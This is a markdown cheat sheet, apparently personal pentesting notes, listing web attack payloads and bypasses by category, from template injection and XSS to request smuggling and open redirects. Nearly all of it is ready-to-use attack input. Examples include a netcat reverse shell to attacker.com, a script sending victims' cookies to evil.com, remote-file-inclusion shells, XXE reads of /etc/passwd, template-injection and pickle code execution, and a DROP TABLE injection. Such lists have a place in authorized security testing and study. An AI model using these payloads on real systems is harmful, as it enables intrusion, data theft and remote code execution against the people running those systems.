# Web_Att&ck

---

## SSTI (Server-Side Template Injection)

### Tools
- `tplmap -u http://target.com/api?name=`

### Payloads
- `{{7*7}}`
- `${7*7}`
- `{{config}}`
- `{{self.__class__.__mro__}}`
- `{{''.__class__.__mro__[1].__subclasses__()}}`
- `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`
- `{% import os %}{{os.popen('id').read()}}`

---

## XSS (Cross-Site Scripting)

### Tools
- `XSStrike -u http://target.com`
- `dalfox url http://target.com`
- `Burp Suite → Scanner`

### Payloads
- `<script>alert(1)</script>`
- `<img src=x onerror=alert(1)>`
- `"><script>alert(1)</script>`
- `javascript:alert(1)`
- `'><svg/onload=alert(1)>`
- `onmouseover=alert(1)`
- `<body onload=alert(1)>`
- `'';!--"<XSS>=&{()}`

---

## CSRF (Cross-Site Request Forgery)

### Tools
- `Burp Suite → Generate CSRF PoC`

### Payload
```html
<html>
<body>
<form action="http://target.com/transfer" method="POST">
<input type="hidden" name="amount" value="1000">
<input type="hidden" name="to" value="attacker">
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

# Web Attacks & Bypass Techniques

---

## CSRF Bypass
- Change `GET` to `POST`
- Remove `Referer` header
- Use `X-Requested-With: XMLHttpRequest`

---

## SSRF (Server-Side Request Forgery)

### Payloads
- `http://169.254.169.254/latest/meta-data/` (AWS)
- `http://127.0.0.1:8080/admin`
- `http://localhost/admin`
- `file:///etc/passwd`
- `dict://127.0.0.1:22`
- `gopher://127.0.0.1:8080/_GET /admin`

### Bypass
- `http://127.0.0.1@evil.com`
- `http://0.0.0.0/admin`
- `http://[::1]/admin`

---

## SQL Injection

### Payloads
- `' OR '1'='1`
- `' UNION SELECT 1,2,3--`
- `'; DROP TABLE users--`
- `' OR SLEEP(5)--`
- `' AND 1=1--`
- `' AND 1=2--`

---

## NoSQL Injection

### Payloads
- `{"$ne": ""}`
- `{"$gt": ""}`
- `{"$regex": ".*"}`
- `{"$or": [{"user": "admin"}, {"user": {"$ne": "invalid"}}]}`
- `{"$where": "1==1"}`

---

## GraphQL Injection

### Payloads
- `{__typename}`
- `{__schema{types{name,fields{name}}}}`
- `query{__schema{types{name}}}`
- `{user(id: "1' OR '1'='1"){name}}`

---

## Command Injection

### Payloads
- `; whoami`
- `| ls -la`
- `&& id`
- `$(whoami)`
- `` `whoami` ``
- `|| ping -c 5 127.0.0.1`
- `; nc -e /bin/sh attacker.com 4444`

### Bypass
- `%0a` (newline)
- `%0d` (carriage return)
- `|` (pipe)
- `&` (background)

---

## LDAP Injection

### Payloads
- `*)(&`
- `admin)(|(password=*`
- `)(uid=*`
- `*)(uid=*`
- `user*)(uid=*`
- `admin)(userPassword=*)`
- `*)(|(uid=*))`

---

## XXE (XML External Entity)

### Payloads
```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]>
<root>&test;</root>

<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "http://evil.com/xxe">]>
<root>&test;</root>

<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "expect://id">]>
<root>&test;</root>
```

---

## XXE Bypass
- `UTF-16` encoding
- `ENTITY` with `CDATA`

---

## Log Forging / Injection

### Payloads
- `%0a` (newline)
- `%0d` (carriage return)
- `\r\n`
- `test%0aadmin`
- `%0d%0aX-Header: injected`
- `%0aUser-Agent: injected`

---

## IDOR (Insecure Direct Object References)

### Payloads
- Change `id=123` to `id=124`
- Change `order_id=1000` to `order_id=1001`
- Change `file=user.pdf` to `file=admin.pdf`
- Change `?user=alice` to `?user=bob`
- Change `uuid` values
- Change `hash` values

---

## Privilege Escalation

### Techniques
- JWT: `"role": "user"` → `"role": "admin"`
- Header: `X-Admin: true`
- Header: `X-User-Role: admin`
- Header: `X-Forwarded-User: admin`
- Cookie: `isAdmin=false` → `isAdmin=true`
- Parameter: `user_type=normal` → `user_type=admin`

---

## Business Logic Flaws

### Payloads
- Change price: `price=100` → `price=0`
- Negative price: `price=100` → `price=-100`
- Use coupon multiple times
- Negative quantity: `quantity=1` → `quantity=-1`
- Amount manipulation: `amount=100` → `amount=9999999`
- Bypass payment gateway
- Race condition on discounts

---

## JWT Attacks

### Payloads
```json
{"alg": "none", "typ": "JWT"}
{"role": "user"} → {"role": "admin"}
```

# Web Application Penetration Testing Notes

## Rate Limiting Bypass

### Techniques

* Header: `X-Forwarded-For: 127.0.0.1`
* Header: `X-Real-IP: 127.0.0.1`
* Header: `X-Originating-IP: 127.0.0.1`
* Header: `X-Remote-IP: 127.0.0.1`
* Proxy Rotator

---

## WebSocket Attacks

### Payloads

```json
{"message": "<script>alert(1)</script>"}
{"id": {"$ne": null}}
{"user": "admin", "role": "admin"}
{"action": "delete", "id": 1}
{"action": "admin", "command": "whoami"}
```

---

## Deserialization Attacks

### Java

```text
ysoserial CommonsCollections1 "calc.exe"
ysoserial CommonsCollections5 "id"
```

### PHP

```text
phpggc Monolog/RCE1 system 'id'
O:8:"stdClass":1:{s:4:"file";s:13:"/etc/passwd";}
```

### Python (Pickle)

```python
__import__('os').system('id')
import pickle; pickle.loads(b"cos\nsystem\n(S'id'\ntR.")
```

### Ruby

```ruby
Marshal.load
```

---

## Cache Poisoning

### Payloads

* `X-Forwarded-Host: evil.com`
* `X-Original-URL: /admin`
* `Host: evil.com`
* `X-HTTP-Method-Override: GET`
* `X-Rewrite-URL: /admin`
* `X-Forwarded-Scheme: http`

---

## File Upload Bypass

### Techniques

* Double extension: `shell.php.jpg`
* Null byte: `shell.php%00.jpg`
* MIME type: `Content-Type: image/jpeg`
* File name: `../../shell.php`
* Case bypass: `shell.pHp`, `shell.PHP`
* Polyglot: `GIF89a<?php system('id'); ?>`
* Valid extension: `shell.php.`
* Double dot: `shell.php..`
* Image magic bytes: `GIF89a`

---

## Path Traversal / Directory Traversal

### Payloads

* `../`
* `../../`
* `../../../etc/passwd`
* `..\windows\win.ini`
* `....//....//etc/passwd`
* `..%2fetc%2fpasswd`
* `..%252fetc%252fpasswd`

### Bypass

* `....//` (double)
* `..././` (dot)
* `%2e%2e%2f` (URL encode)
* `%c0%ae%c0%ae%c0%af` (UTF-8)

---

## File Inclusion (LFI/RFI)

### LFI Payloads

* `/etc/passwd`
* `/etc/hosts`
* `/proc/self/environ`
* `php://filter/convert.base64-encode/resource=index.php`
* `php://input`
* `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==`

### RFI Payloads

* `http://evil.com/shell.txt`
* `http://evil.com/shell.txt?`
* `http://evil.com/shell.txt%00`

---

## Race Condition

### Scenarios

* Discount abuse
* Multiple withdrawals
* Registration bypass
* Token generation

### Techniques

* Send multiple requests simultaneously
* Use `Connection: keep-alive`
* Use `HTTP/2` multiplexing

---

## Session Hijacking

### Payloads

```html
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
```

* Predictable session IDs
* Session fixation: `SESSIONID=attacker`

### Defense

* Use `Secure` flag
* Use `HttpOnly` flag

---

## Clickjacking

### Payload

```html
<html>
<head>
<style>
iframe {
  position: absolute;
  opacity: 0.5;
  width: 100%;
  height: 100%;
  top: 0;
  left: 0;
}
button {
  position: absolute;
  top: 200px;
  left: 200px;
  z-index: 1;
}
</style>
</head>
<body>
<button>Click Me</button>
<iframe src="http://target.com/admin"></iframe>
</body>
</html>
```

### Bypass

* Remove `X-Frame-Options` header

---

## HTTP Request Smuggling

### Payloads

* `Content-Length: 13` + `Transfer-Encoding: chunked`
* `0\r\n\r\n` (CL.TE)
* `GET /admin HTTP/1.1\r\nHost: target.com` ([TE.CL](https://TE.CL))
* `Content-Length: 0\r\n\r\nPOST /admin` ([CL.CL](https://CL.CL))

### Bypass

* Use `HTTP/2` downgrade

---

## Host Header Injection

### Payloads

* `Host: evil.com`
* `Host: 127.0.0.1`
* `Host: target.com:8080`
* `Host: target.com@evil.com`
* `X-Forwarded-Host: evil.com`
* `X-Original-Host: evil.com`

### Bypass

* `Host: target.com,evil.com`
* `Host: target.com;evil.com`

---

## CORS Misconfiguration

### Payloads

* `Origin: http://evil.com`
* `Origin: null`
* `Origin: http://target.com.evil.com`
* `Origin: http://evil.com?`
* `Origin: http://127.0.0.1`

### Bypass

* Use `Access-Control-Allow-Origin: *`

---

## Open Redirect

### Payloads

* `http://evil.com`
* `https://evil.com`
* `//evil.com`
* `///evil.com`
* `javascript:alert(1)`
* `data:text/html,<script>alert(1)</script>`
* `%0ahttp://evil.com`
* `?url=http://evil.com`

### Bypass

* `//evil.com%2F%2Ftarget.com`
* `http://evil.com@target.com`
* `http://evil.com%2F%2Ftarget.com`
